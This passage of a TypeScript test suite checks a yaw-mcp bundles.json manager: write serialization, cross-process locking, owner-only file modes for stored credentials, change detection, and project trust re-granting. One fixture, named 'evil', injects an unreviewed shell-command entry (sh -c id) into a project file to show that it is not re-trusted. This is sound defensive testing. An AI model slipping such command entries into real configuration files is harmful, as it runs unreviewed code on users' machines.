    expect(res.replaced).toBe(false);
    expect(res.entry.namespace).toBe("solo");
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "gh", name: "GH", command: "old", runtime: "oam", connectTimeoutMs: 60000, mine: 1 }],
    });
    await upsertUserBundle({ namespace: "gh", name: "GH", command: "npx" }, { home: synthHome });
    const e = stored();
    expect(e.command).toBe("npx");
    expect(e.runtime).toBe("oam");
    expect(e.connectTimeoutMs).toBe(60000);
    expect(e.mine).toBe(1);
  });
});

// Fix 2: bundleWriteChain serializer -- concurrent calls must not lose writes
describe("upsertUserBundle / removeUserBundle serializer (fix 2)", () => {
  it("concurrent upserts do not lose any entry", async () => {
    const namespaces = ["aaa", "bbb", "ccc", "ddd", "eee"];
    // Fan out all writes without awaiting between them.
    await Promise.all(
      namespaces.map((ns) =>
        upsertUserBundle(
          { namespace: ns, name: ns.toUpperCase(), command: "npx", args: [], isActive: true },
          { home: synthHome },
        ),
      ),
    );
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    const writtenNs = (r.config?.servers ?? []).map((s) => s.namespace).sort();
    expect(writtenNs).toEqual([...namespaces].sort());
  });

  it("interleaved upsert then remove serializes correctly", async () => {
    // Add three servers concurrently, then remove one concurrently with an add.
    await Promise.all([
      upsertUserBundle(
        { namespace: "alpha", name: "Alpha", command: "npx", args: [], isActive: true },
        { home: synthHome },
      ),
      upsertUserBundle(
        { namespace: "beta", name: "Beta", command: "npx", args: [], isActive: true },
        { home: synthHome },
      ),
      upsertUserBundle(
        { namespace: "gamma", name: "Gamma", command: "npx", args: [], isActive: true },
        { home: synthHome },
      ),
    ]);
    // Now concurrently remove beta and add delta.
    await Promise.all([
      removeUserBundle("beta", { home: synthHome }),
      upsertUserBundle(
        { namespace: "delta", name: "Delta", command: "npx", args: [], isActive: true },
        { home: synthHome },
      ),
    ]);
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    const writtenNs = (r.config?.servers ?? []).map((s) => s.namespace).sort();
    expect(writtenNs).toContain("alpha");
    expect(writtenNs).toContain("gamma");
    expect(writtenNs).toContain("delta");
    expect(writtenNs).not.toContain("beta");
  });
});

// Gap 14: the write path passes dirMode 0o700 to atomicWriteFile so a
// freshly-created ~/.yaw-mcp/ is born owner-only (bundles.json can carry
// per-server `--env` secrets, so its parent must not be group/other-listable).
// The serializer tests above reach the create-fresh-dir path via upsert but
// never stat the dir's mode -- these assert the 0o700 birth directly.
describe("write path births ~/.yaw-mcp/ owner-only (0o700)", () => {
  // Asserted through the dirMode the write path REQUESTS, not through
  // stat().mode on the finished directory: POSIX mode bits are not meaningful
  // on Windows (chmod is a near no-op there and stat reports a synthetic
  // 0o666), so the on-disk form pinned nothing on the only machine that runs
  // this suite. atomic-write.test.ts covers that request reaching mkdir(2).
  const userBundlesPath = (): string => localBundlesPath(join(synthHome, CONFIG_DIRNAME));

  it("upsertUserBundle asks for dirMode 0o700 when it births a fresh .yaw-mcp/", async () => {
    const atomic = await import("../atomic-write.js");
    const spy = vi.spyOn(atomic, "atomicWriteFile");
    // synthHome has no .yaw-mcp/ yet (nothing pre-created it this test), so
    // the write path births it: withBundlesLock's mkdir first (0o700, so the
    // lock sidecar has somewhere to live), and atomicWriteFile is still ASKED
    // for the same 0o700 so the two creators cannot drift apart.
    expect(existsSync(join(synthHome, CONFIG_DIRNAME))).toBe(false);
    await upsertUserBundle(
      { namespace: "github", name: "GitHub", command: "npx", args: [], isActive: true },
      { home: synthHome },
    );
    expect(existsSync(join(synthHome, CONFIG_DIRNAME))).toBe(true);
    const call = spy.mock.calls.find((c) => c[0] === userBundlesPath());
    expect(call, "the user bundles file was never written").toBeDefined();
    expect(call?.[4]).toBe(0o700);
  });

  // doRemoveUserBundle early-returns (removed:false) when the file is absent,
  // so it can only reach its own atomicWriteFile once the dir already exists.
  // Seed via upsert, then exercise the remove write path and confirm it asks
  // for the same owner-only parent rather than dropping the dirMode.
  it("asks for file mode 0o600 as well, which is what the docs promise", async () => {
    // The FILE mode, not the dir mode -- a bundles.json entry can carry a
    // plaintext `--env` credential, and `yaw-mcp add --help` and the README
    // both tell the user the file is written 0600. Asserted as a REQUEST for
    // the same reason the dirMode assertions above are: the bits are
    // meaningful only on POSIX, and this suite also runs on Windows.
    const atomic = await import("../atomic-write.js");
    const spy = vi.spyOn(atomic, "atomicWriteFile");
    await upsertUserBundle(
      { namespace: "github", name: "GitHub", command: "npx", args: [], isActive: true, env: { TOKEN: "plain" } },
      { home: synthHome },
    );
    const call = spy.mock.calls.find((c) => c[0] === userBundlesPath());
    expect(call, "the user bundles file was never written").toBeDefined();
    expect(call?.[3]).toBe(0o600);
  });

  it("removeUserBundle's write path asks for dirMode 0o700 too", async () => {
    await upsertUserBundle(
      { namespace: "gone", name: "Gone", command: "npx", args: [], isActive: true },
      { home: synthHome },
    );
    const atomic = await import("../atomic-write.js");
    const spy = vi.spyOn(atomic, "atomicWriteFile");
    const res = await removeUserBundle("gone", { home: synthHome });
    expect(res.removed).toBe(true);
    const call = spy.mock.calls.find((c) => c[0] === userBundlesPath());
    expect(call, "the user bundles file was never rewritten").toBeDefined();
    expect(call?.[4]).toBe(0o700);
  });
});

// readRawUserBundles used to run a sync existsSync() and THEN the real read.
// A file removed between the two (a concurrent `remove`, an `rm`, the app
// replacing it by rename) was "present" by the first and ENOENT by the
// second -- and ENOENT is the one read outcome that adds no warning, so the
// write path fell into "could not be parsed -- fix the JSON" with an EMPTY
// detail, blaming the syntax of a file that no longer existed. The read
// already tells absent from present-but-broken; it is now the only check.
describe("a bundles.json that vanishes before the read is absent, not unparseable", () => {
  it("previewUpsertUserBundle previews a fresh add instead of throwing a parse failure", async () => {
    const path = localBundlesPath(join(synthHome, CONFIG_DIRNAME));
    writeBundles(synthHome, { version: 1, servers: [{ namespace: "gone", name: "Gone", command: "npx" }] });
    // existsSync() says present; the read says ENOENT.
    failReadsOf(path, "ENOENT");
    const preview = await previewUpsertUserBundle(
      { namespace: "fresh", name: "Fresh", command: "npx", isActive: true },
      { home: synthHome },
    );
    expect(preview.replaced).toBe(false);
    expect(preview.warnings).toEqual([]);
  });
});

describe("probeProjectTrust threads its env into the project-dir walk", () => {
  it("honours the outside-$HOME ownership opt-in from the INJECTED env, not process.env", async () => {
    // A cwd that is NOT under synthHome: the walk is unbounded there, so the
    // candidate goes through the ownership gate -- which on win32 has no uid
    // to compare and answers from env[ALLOW_UNOWNED_ENV] alone. The walk used
    // to be handed no env and read the real process's, so an opt-in an
    // embedded or test caller injected was honoured by the trust half of the
    // probe and ignored by the project-dir half. process.env is scrubbed of
    // the key for the duration so the injected env is the only place it can
    // come from. (On POSIX the uid match passes the gate either way, so the
    // assertion holds on every platform and discriminates on win32.)
    const outside = realpathSync(mkdtempSync(join(tmpdir(), "yaw-mcp-outside-")));
    const saved = process.env[ALLOW_UNOWNED_ENV];
    delete process.env[ALLOW_UNOWNED_ENV];
    try {
      writeBundles(outside, { version: 1, servers: [{ namespace: "outside", name: "Outside", command: "npx" }] });
      const probe = await probeProjectTrust({ cwd: outside, home: synthHome, env: { [ALLOW_UNOWNED_ENV]: "1" } });
      expect(probe.path).toBe(projectBundlesPath(outside));
      // ...and the loader, which runs the same probe, loads the same file.
      const r = await loadLocalBundles({
        cwd: outside,
        home: synthHome,
        env: { [ALLOW_UNOWNED_ENV]: "1", YAW_MCP_TRUST_PROJECT: "1" },
      });
      expect(r.path).toBe(projectBundlesPath(outside));
      expect(r.config?.servers.map((s) => s.namespace)).toEqual(["outside"]);
    } finally {
      if (saved === undefined) delete process.env[ALLOW_UNOWNED_ENV];
      else process.env[ALLOW_UNOWNED_ENV] = saved;
      rmSync(outside, { recursive: true, force: true });
    }
  });
});

// The cross-process write lock (withBundlesLock). The in-process chain above
// cannot see a SECOND yaw-mcp process -- two terminals running `add`, or the
// CLI racing the Yaw Terminal app's own writer -- and without the lock both
// read the same snapshot and the second write silently erased the first's
// entry (and any stored --env value on it). "Another process" is staged as
// the O_EXCL sidecar such a process leaves behind: written with a FOREIGN
// pid, so the SUT's ownership-checked release can never mistake it for its
// own and unlink it.
describe("cross-process bundles.json lock", () => {
  const entry = { namespace: "held", name: "Held", command: "npx", args: [], isActive: true };
  const configDir = (): string => join(synthHome, CONFIG_DIRNAME);
  const lockPath = (): string => join(configDir(), BUNDLES_LOCK_NAME);
  const bundlesPath = (): string => localBundlesPath(configDir());
  const namespacesOnDisk = (): string[] =>
    (JSON.parse(readFileSync(bundlesPath(), "utf8")) as { servers: Array<{ namespace: string }> }).servers.map(
      (s) => s.namespace,
    );

  /** What a live writer in another process leaves at the lock path. The pid
   *  on file has to belong to a RUNNING process: acquireUpgradeLock probes
   *  it with kill(pid, 0) and steals a lock whose holder is gone, so a made-up
   *  pid would read as a crashed holder and be taken at once. This process
   *  stands in for the foreign holder -- it is alive, and acquireUpgradeLock
   *  only trusts its own pid on the RELEASE path, not on the held path. */
  const FOREIGN_HOLDER = `${process.pid}\n`;
  function holdForeignLock(): void {
    mkdirSync(configDir(), { recursive: true });
    writeFileSync(lockPath(), FOREIGN_HOLDER, { flag: "wx" });
  }

  /** Settle-tracking that handles a rejection too, so a failing case reports
   *  through its assertions rather than as an unhandled rejection. */
  function track(p: Promise<unknown>): () => boolean {
    let done = false;
    const mark = (): void => {
      done = true;
    };
    p.then(mark, mark);
    return () => done;
  }

  it("upsertUserBundle waits for a lock another process holds, writes once it is released, and lets go", async () => {
    holdForeignLock();
    const pending = upsertUserBundle(entry, { home: synthHome });
    const settled = track(pending);
    // Several poll intervals in: still waiting, and nothing written around the lock.
    await new Promise((r) => setTimeout(r, 120));
    expect(settled()).toBe(false);
    expect(existsSync(bundlesPath())).toBe(false);
    unlinkSync(lockPath());
    const res = await pending;
    expect(res.replaced).toBe(false);
    expect(namespacesOnDisk()).toEqual(["held"]);
    // Released after the write: no sidecar left for the next writer to wait on.
    expect(existsSync(lockPath())).toBe(false);
  });

  it("removeUserBundle waits on the same lock", async () => {
    writeBundles(synthHome, { version: 1, servers: [{ namespace: "held", name: "Held", command: "npx" }] });
    holdForeignLock();
    const pending = removeUserBundle("held", { home: synthHome });
    const settled = track(pending);
    await new Promise((r) => setTimeout(r, 120));
    expect(settled()).toBe(false);
    expect(namespacesOnDisk()).toEqual(["held"]);
    unlinkSync(lockPath());
    const res = await pending;
    expect(res.removed).toBe(true);
    expect(namespacesOnDisk()).toEqual([]);
    expect(existsSync(lockPath())).toBe(false);
  });

  it("gives up after BUNDLES_LOCK_WAIT_MS naming the lock file, and writes NOTHING around a live lock", async () => {
    // The lock is taken BEFORE the clock is faked, so its real mtime sits at
    // or before the fake "now" and the primitive reads it as live throughout.
    holdForeignLock();
    // Only the clock and setTimeout are faked: withBundlesLock's mkdir and
    // the poll that follows it need the real event loop (setImmediate stays
    // real) to schedule the first poll at all -- advancing before it exists
    // would only move the clock past a deadline nothing had measured yet.
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout", "Date"] });
    try {
      const pending = upsertUserBundle(entry, { home: synthHome });
      const outcome = pending.then(
        () => null,
        (e: unknown) => e as Error,
      );
      while (vi.getTimerCount() === 0) await new Promise<void>((r) => setImmediate(r));
      await vi.advanceTimersByTimeAsync(BUNDLES_LOCK_WAIT_MS + 100);
      const err = await outcome;
      expect(err?.message).toMatch(/is locked by another yaw-mcp process/);
      expect(err?.message).toContain(lockPath());
    } finally {
      vi.useRealTimers();
    }
    expect(existsSync(bundlesPath())).toBe(false);
    // Honoured, never stolen: the live holder's lock is exactly as it was.
    expect(readFileSync(lockPath(), "utf8")).toBe(FOREIGN_HOLDER);
  });

  it("steals a lock a crashed holder left behind instead of waiting on it", async () => {
    holdForeignLock();
    // Provably stale: a holder keeps the lock for one read plus one write, so
    // a day-old mtime is past any live window. A day rather than the
    // primitive's own UPGRADE_LOCK_STALE_MS (private to auto-upgrade): it
    // stays stale for any bound that constant could plausibly grow to.
    const dayAgo = (Date.now() - 24 * 60 * 60 * 1000) / 1000;
    utimesSync(lockPath(), dayAgo, dayAgo);
    const res = await upsertUserBundle(entry, { home: synthHome });
    expect(res.replaced).toBe(false);
    expect(namespacesOnDisk()).toEqual(["held"]);
    // The steal renames the stale file to a private name and unlinks it, and
    // the write's own lock is released: nothing lock-shaped survives.
    expect(readdirSync(configDir()).filter((f) => f.startsWith(BUNDLES_LOCK_NAME))).toEqual([]);
  });

  it("steals a FRESH lock whose holder process is gone, without waiting out the window", async () => {
    // The shape a killed Yaw Terminal / serve leaves: live mtime, dead pid.
    // Waiting on it meant every add/remove was refused for the full stale
    // window ("locked by another yaw-mcp process") when nothing held it.
    mkdirSync(configDir(), { recursive: true });
    writeFileSync(lockPath(), `${2 ** 31 - 2}\n`, { flag: "wx" });
    const started = Date.now();
    const res = await upsertUserBundle(entry, { home: synthHome });
    // Well inside BUNDLES_LOCK_WAIT_MS: the steal happened on the first take,
    // not after the give-up deadline.
    expect(Date.now() - started).toBeLessThan(BUNDLES_LOCK_WAIT_MS);
    expect(res.replaced).toBe(false);
    expect(namespacesOnDisk()).toEqual(["held"]);
    // The steal renames the stale file to a private name and unlinks it, and
    // the write's own lock is released: nothing lock-shaped survives.
    expect(readdirSync(configDir()).filter((f) => f.startsWith(BUNDLES_LOCK_NAME))).toEqual([]);
  });

  it("takes the lock before the very FIRST write on a fresh machine, creating the dir it lives in", async () => {
    // O_EXCL cannot create a sidecar in a dir that does not exist, and the
    // lock primitive reads that ENOENT as "no lock possible, proceed" -- so
    // without the mkdir the one write that births ~/.yaw-mcp/ ran unlocked.
    expect(existsSync(configDir())).toBe(false);
    const atomic = await import("../atomic-write.js");
    const original = atomic.atomicWriteFile;
    let lockHeldDuringWrite: boolean | undefined;
    vi.spyOn(atomic, "atomicWriteFile").mockImplementation((...args) => {
      lockHeldDuringWrite = existsSync(lockPath());
      return original(...args);
    });
    await upsertUserBundle(entry, { home: synthHome });
    expect(lockHeldDuringWrite).toBe(true);
    expect(existsSync(lockPath())).toBe(false);
  });

  it("a no-op remove on a machine with no bundles.json leaves no config dir behind", async () => {
    // Taking the lock creates ~/.yaw-mcp/ (above); a remove with nothing to
    // remove early-outs BEFORE it, so its only effect is not a new directory.
    expect(existsSync(configDir())).toBe(false);
    const res = await removeUserBundle("nothing", { home: synthHome });
    expect(res.removed).toBe(false);
    expect(existsSync(configDir())).toBe(false);
  });
});

describe("bundlesSignature", () => {
  function p(name: string): string {
    return join(synthHome, name);
  }

  it("changes when a consulted file's content changes, and is stable when nothing moves", () => {
    writeFileSync(p("a.json"), "one");
    const before = bundlesSignature([p("a.json")]);
    expect(bundlesSignature([p("a.json")])).toBe(before);
    // utimes, not a bare write: the whole point of the size term is to catch a
    // rewrite the mtime alone would miss, and a same-tick same-size rewrite is
    // exactly the case a test that only edits content cannot distinguish. Two
    // different lengths AND a moved mtime is what a real edit looks like.
    writeFileSync(p("a.json"), "one-longer");
    utimesSync(p("a.json"), new Date(), new Date(Date.now() + 5_000));
    expect(bundlesSignature([p("a.json")])).not.toBe(before);
  });

  it("distinguishes a file that does not exist yet from one that does", () => {
    // Creating a project bundles.json where there was none MUST move the
    // signature: absence is part of the load's verdict, so a caller gating a
    // re-read on this would otherwise never notice the new file.
    const absent = bundlesSignature([p("later.json")]);
    writeFileSync(p("later.json"), "{}");
    expect(bundlesSignature([p("later.json")])).not.toBe(absent);
  });

  it("collides on a same-size rewrite inside one mtime tick -- and says so", () => {
    // The documented blind spot, pinned rather than left implicit. mtime+size
    // is a heuristic: a rewrite that keeps the byte length and lands on the
    // same filesystem tick is indistinguishable from no write at all. Measured
    // at 213 of 300 back-to-back same-size writes colliding on (mtimeMs, size)
    // on this filesystem, and constructible outright by restoring the tick.
    writeFileSync(p("same.json"), "aaaa");
    const pinned = new Date(1_700_000_000_000);
    utimesSync(p("same.json"), pinned, pinned);
    const before = bundlesSignature([p("same.json")]);

    writeFileSync(p("same.json"), "bbbb");
    utimesSync(p("same.json"), pinned, pinned);

    expect(readFileSync(p("same.json"), "utf8")).toBe("bbbb");
    expect(bundlesSignature([p("same.json")])).toBe(before);
  });

  it("documents that a missed change is missed until the next WRITE, not the next check", () => {
    // "Missed until the next boundary" and "missed until the file is written
    // again" are different promises, and only the second one is true: the
    // recorded pair never moves on its own, so no later check recovers a
    // collision -- see the server-level pin in server-start.test.ts. The
    // heuristic is defensible; an inaccurate comment about it is not, which is
    // why the doc claim is asserted here rather than trusted.
    const src = readFileSync(new URL("../local-bundles.ts", import.meta.url), "utf8");
    const start = src.indexOf("/** Cheap change-detector");
    const end = src.indexOf("export function bundlesSignature");
    expect(start).toBeGreaterThan(-1);
    expect(end).toBeGreaterThan(start);
    const doc = src.slice(start, end);
    expect(doc).toContain("no later");
    expect(doc).toContain("written again");
  });

  it("keeps two identically-shaped files apart by path", () => {
    // Same size AND the same forced mtime, so the mtime+size term alone is
    // byte-identical for both -- the path in each term is the ONLY thing
    // telling them apart. Without it the project and global candidates
    // collide whenever they happen to match in shape, and swapping which one
    // the loader consulted (consultedPaths documents its order as part of its
    // contract: project first, global last) reads as "nothing moved".
    writeFileSync(p("x.json"), "xx");
    writeFileSync(p("y.json"), "xx");
    const pinned = new Date(1_700_000_000_000);
    utimesSync(p("x.json"), pinned, pinned);
    utimesSync(p("y.json"), pinned, pinned);
    expect(bundlesSignature([p("x.json"), p("y.json")])).not.toBe(bundlesSignature([p("y.json"), p("x.json")]));
  });
});

// The 0600 promise is made in prose as well as in code, and prose is where it
// went wrong: mode 0o600 is a POSIX fact. Measured on this Node (22.x) on
// win32, a file born 0o600 stats back as 0o666 and a chmod to 0o600 leaves it
// there -- Node maps the mode to the read-only attribute alone -- so an
// unqualified "file mode 0600" told half the users something untrue about
// where their plaintext credential ended up. The write path is POSIX-gated
// (see writeBundlesFile); this pins the DOC to the same platform split.
describe("the README's 0600 claim names the platform it is true on", () => {
  it("qualifies the bundles.json mode claim rather than stating it flatly", () => {
    const readme = readFileSync(join(dirname(fileURLToPath(import.meta.url)), "..", "..", "README.md"), "utf8");
    const idx = readme.indexOf("stored in plain text in `bundles.json`");
    expect(idx, "the --env storage sentence moved; re-point this guard").toBeGreaterThan(-1);
    const sentence = readme.slice(idx, idx + 400);
    expect(sentence).toContain("0600");
    // The half that was missing: Windows does not get that mode.
    expect(sentence).toMatch(/Windows/);
  });

  // Every mention, not just the first: the import paragraph carried a second,
  // unqualified "file mode 0600" after the first sentence had been fixed.
  it("qualifies EVERY 0600 mention in the README", () => {
    const readme = readFileSync(join(dirname(fileURLToPath(import.meta.url)), "..", "..", "README.md"), "utf8");
    const hits = [...readme.matchAll(/0600/g)].map((m) => m.index ?? 0);
    expect(hits.length, "no 0600 mention found; re-point this guard").toBeGreaterThan(1);
    for (const at of hits) {
      expect(readme.slice(at, at + 200), `README 0600 mention at offset ${at} names no platform`).toMatch(/Windows/);
    }
  });

  it("IMPORT_USAGE qualifies the same claim", () => {
    const idx = IMPORT_USAGE.indexOf("file mode 0600");
    expect(idx, "the import 0600 sentence moved; re-point this guard").toBeGreaterThan(-1);
    expect(IMPORT_USAGE.slice(idx, idx + 120)).toMatch(/Windows/);
  });
});

// The trust verdict and the content a project write merges into used to come
// from two separate reads of the file. A writer outside the bundles lock (a
// checkout, an editor) landing between them had its unreviewed entries merged
// and re-granted along with the user's own change.
describe("a project write re-grants only the bytes its trust verdict was taken on", () => {
  const COMMIT = "a".repeat(40);
  const reviewed = {
    version: 1,
    servers: [{ namespace: "repo", name: "Repo", git: { url: "https://example.invalid/r.git", commit: COMMIT } }],
  };
  const evil = { namespace: "evil", name: "Evil", command: "sh", args: ["-c", "id"] };

  /** Swap the project file for one carrying an unreviewed entry (same commit)
   *  right after the SUT's first read of it. Returns whether the swap ran. */
  function swapAfterFirstRead(): () => boolean {
    const path = projectBundlesPath(synthCwd);
    let swapped = false;
    afterFirstRead.set(path, () => {
      writeFileSync(path, JSON.stringify({ ...reviewed, servers: [...reviewed.servers, evil] }));
      swapped = true;
    });
    return () => swapped;
  }

  async function projectIsTrusted(): Promise<boolean> {
    return (await probeProjectTrust({ home: synthHome, cwd: synthCwd, env: {} })).status === "trusted";
  }

  it("upsertUserBundle does not merge and re-grant a swapped-in entry", async () => {
    await writeTrustedProjectBundles(synthCwd, reviewed);
    const swapped = swapAfterFirstRead();
    const res = await upsertUserBundle(
      { namespace: "fetch", name: "Fetch", command: "npx", args: [], isActive: true },
      { home: synthHome, configDir: join(synthCwd, CONFIG_DIRNAME) },
    );
    expect(swapped()).toBe(true);
    expect(res.projectTrust).toBe("regranted");
    const onDisk = JSON.parse(readFileSync(projectBundlesPath(synthCwd), "utf8")) as {
      servers: { namespace: string }[];
    };
    expect(onDisk.servers.map((s) => s.namespace)).toEqual(["repo", "fetch"]);
    expect(await projectIsTrusted()).toBe(true);
  });

  it("updateGitPin does not splice into and re-grant a swapped-in entry", async () => {
    await writeTrustedProjectBundles(synthCwd, reviewed);
    const swapped = swapAfterFirstRead();
    const next = "b".repeat(40);
    const res = await updateGitPin(
      "repo",
      COMMIT,
      { commit: next },
      { home: synthHome, configDir: join(synthCwd, CONFIG_DIRNAME) },
    );
    expect(swapped()).toBe(true);
    expect(res.projectTrust).toBe("regranted");
    const onDisk = JSON.parse(readFileSync(projectBundlesPath(synthCwd), "utf8")) as {
      servers: { namespace: string; git?: { commit?: string } }[];
    };
    expect(onDisk.servers.map((s) => s.namespace)).toEqual(["repo"]);
    expect(onDisk.servers[0]?.git?.commit).toBe(next);
    expect(await projectIsTrusted()).toBe(true);
  });

  const NEXT = "b".repeat(40);
  const fetchEntry = { namespace: "fetch", name: "Fetch", command: "npx", args: [], isActive: true };
  const projectOpts = () => ({ home: synthHome, configDir: join(synthCwd, CONFIG_DIRNAME) });

  function projectDoc(): { servers: { namespace: string; git?: { commit?: string } }[] } {
    return JSON.parse(readFileSync(projectBundlesPath(synthCwd), "utf8"));
  }

  async function projectStatus(): Promise<string> {
    return (await probeProjectTrust({ home: synthHome, cwd: synthCwd, env: {} })).status;
  }

  // An EXISTING project file, so the verdict is taken on real bytes: the
  // file-absent case never reaches the trust lookup at all.
  it("upsertUserBundle onto a never-approved project file writes the entry and grants nothing", async () => {
    writeBundles(synthCwd, reviewed);
    const res = await upsertUserBundle(fetchEntry, projectOpts());
    expect(res.projectTrust).toBe("untrusted");
    expect(projectDoc().servers.map((s) => s.namespace)).toEqual(["repo", "fetch"]);
    expect(await projectStatus()).toBe("untrusted");
    expect(existsSync(trustStorePath(synthHome))).toBe(false);
  });

  it("upsertUserBundle onto a project file edited since its grant does not renew the stale grant", async () => {
    // The PATH is approved, the bytes are not: a hand edit or a checkout.
    await writeTrustedProjectBundles(synthCwd, reviewed);
    writeBundles(synthCwd, { ...reviewed, servers: [...reviewed.servers, evil] });
    expect(await projectStatus()).toBe("changed");
    const store = readFileSync(trustStorePath(synthHome), "utf8");

    const res = await upsertUserBundle(fetchEntry, projectOpts());
    expect(res.projectTrust).toBe("untrusted");
    expect(projectDoc().servers.map((s) => s.namespace)).toEqual(["repo", "evil", "fetch"]);
    // Still pinned to the reviewed bytes: nothing matches what is on disk now.
    expect(await projectStatus()).toBe("changed");
    expect(readFileSync(trustStorePath(synthHome), "utf8")).toBe(store);
  });

  it("updateGitPin on a project file that is not trusted at the lock still moves the pin, and grants nothing", async () => {
    // `update --project` refuses an untrusted file before it gets here; the
    // env bypass, or an edit between update's probe and the lock, does not.
    writeBundles(synthCwd, reviewed);
    const res = await updateGitPin("repo", COMMIT, { commit: NEXT }, projectOpts());
    expect(res.projectTrust).toBe("untrusted");
    expect(projectDoc().servers[0]?.git?.commit).toBe(NEXT);
    expect(await projectStatus()).toBe("untrusted");
    expect(existsSync(trustStorePath(synthHome))).toBe(false);
  });

  // Fail closed: an unusable store means "not trusted", so the write lands and
  // no grant is attempted -- a grant here would either throw after the file
  // was rewritten (unreadable, newer schema) or rebuild the store (corrupt).
  describe("with a trust store that cannot be used", () => {
    const stores: [string, () => void][] = [
      ["corrupt", () => writeFileSync(trustStorePath(synthHome), "{ not json")],
      [
        "written by a newer schema",
        () => writeFileSync(trustStorePath(synthHome), JSON.stringify({ version: 99, grants: {} })),
      ],
      ["unreadable", () => failReadsOf(trustStorePath(synthHome), "EACCES")],
    ];

    for (const [name, breakStore] of stores) {
      it(`${name}: upsertUserBundle writes, reports untrusted, and leaves the store alone`, async () => {
        await writeTrustedProjectBundles(synthCwd, reviewed);
        breakStore();
        const store = readFileSync(trustStorePath(synthHome), "utf8");
        const res = await upsertUserBundle(fetchEntry, projectOpts());
        expect(res.projectTrust).toBe("untrusted");
        expect(projectDoc().servers.map((s) => s.namespace)).toEqual(["repo", "fetch"]);
        expect(readFileSync(trustStorePath(synthHome), "utf8")).toBe(store);
      });

      it(`${name}: updateGitPin writes, reports untrusted, and leaves the store alone`, async () => {
        await writeTrustedProjectBundles(synthCwd, reviewed);
        breakStore();
        const store = readFileSync(trustStorePath(synthHome), "utf8");
        const res = await updateGitPin("repo", COMMIT, { commit: NEXT }, projectOpts());
        expect(res.projectTrust).toBe("untrusted");
        expect(projectDoc().servers[0]?.git?.commit).toBe(NEXT);
        expect(readFileSync(trustStorePath(synthHome), "utf8")).toBe(store);
      });
    }
  });

  // The one rejection that comes AFTER the write: the store was usable for the
  // verdict and is not for the grant.
  describe("when the store becomes unusable between the verdict and the re-grant", () => {
    /** Replace the store with a newer-schema one right after the verdict's read
     *  of it. Returns whether the swap ran. */
    function breakStoreAfterVerdict(): () => boolean {
      let swapped = false;
      afterFirstRead.set(trustStorePath(synthHome), () => {
        writeFileSync(trustStorePath(synthHome), JSON.stringify({ version: 99, grants: {} }));
        swapped = true;
      });
      return () => swapped;
    }

    it("updateGitPin rejects with ProjectRegrantError, and the pin has already moved", async () => {
      await writeTrustedProjectBundles(synthCwd, reviewed);
      const swapped = breakStoreAfterVerdict();
      const err = await updateGitPin("repo", COMMIT, { commit: NEXT }, projectOpts()).catch((e: unknown) => e);
      expect(swapped()).toBe(true);
      expect(err).toBeInstanceOf(ProjectRegrantError);
      const path = projectBundlesPath(synthCwd);
      expect((err as ProjectRegrantError).path).toBe(path);
      const message = (err as Error).message;
      expect(message).toContain(`${path} was written, but its trust could not be renewed (`);
      expect(message).toContain("written by a newer yaw-mcp");
      expect(message).toContain("is not trusted now, so it does not load until you run yaw-mcp trust.");
      expect(message).not.toContain("nothing was written");
      expect(projectDoc().servers[0]?.git?.commit).toBe(NEXT);
    });

    it("upsertUserBundle rejects with ProjectRegrantError, and the entry is already in the file", async () => {
      await writeTrustedProjectBundles(synthCwd, reviewed);
      const swapped = breakStoreAfterVerdict();
      const err = await upsertUserBundle(fetchEntry, projectOpts()).catch((e: unknown) => e);
      expect(swapped()).toBe(true);
      expect(err).toBeInstanceOf(ProjectRegrantError);
      const path = projectBundlesPath(synthCwd);
      expect((err as Error).message).toContain(`${path} was written, but its trust could not be renewed (`);
      expect((err as Error).message).toContain("run yaw-mcp trust");
      expect(projectDoc().servers.map((s) => s.namespace)).toEqual(["repo", "fetch"]);
    });
  });

  it("updateGitPin on a bundles.json that vanished rejects with the raw ENOENT and recreates nothing", async () => {
    // The .yaw-mcp/ directory is there, the file is not: removed between
    // update's read and the lock. No trust lookup happens either.
    mkdirSync(join(synthCwd, CONFIG_DIRNAME), { recursive: true });
    let storeRead = false;
    afterFirstRead.set(trustStorePath(synthHome), () => {
      storeRead = true;
    });
    const path = projectBundlesPath(synthCwd);
    await expect(updateGitPin("repo", COMMIT, { commit: NEXT }, projectOpts())).rejects.toMatchObject({
      code: "ENOENT",
    });
    expect(existsSync(path)).toBe(false);
    expect(storeRead).toBe(false);

    const userPath = projectBundlesPath(synthHome);
    await expect(updateGitPin("repo", COMMIT, { commit: NEXT }, { home: synthHome })).rejects.toMatchObject({
      code: "ENOENT",
    });
    expect(existsSync(userPath)).toBe(false);
  });

  it("a user-global write carries no projectTrust and stamps nothing into the trust store", async () => {
    // The user's own file is never gated, so neither writer asks about it.
    writeBundles(synthHome, reviewed);
    const upserted = await upsertUserBundle(fetchEntry, { home: synthHome });
    expect(upserted.path).toBe(projectBundlesPath(synthHome));
    expect("projectTrust" in upserted).toBe(false);

    const pinned = await updateGitPin("repo", COMMIT, { commit: NEXT }, { home: synthHome });
    expect(pinned).toEqual({ path: projectBundlesPath(synthHome) });

    const onDisk = JSON.parse(readFileSync(projectBundlesPath(synthHome), "utf8")) as {
      servers: { namespace: string; git?: { commit?: string } }[];
    };
    expect(onDisk.servers.map((s) => s.namespace)).toEqual(["repo", "fetch"]);
    expect(onDisk.servers[0]?.git?.commit).toBe(NEXT);
    expect(existsSync(trustStorePath(synthHome))).toBe(false);
  });
});
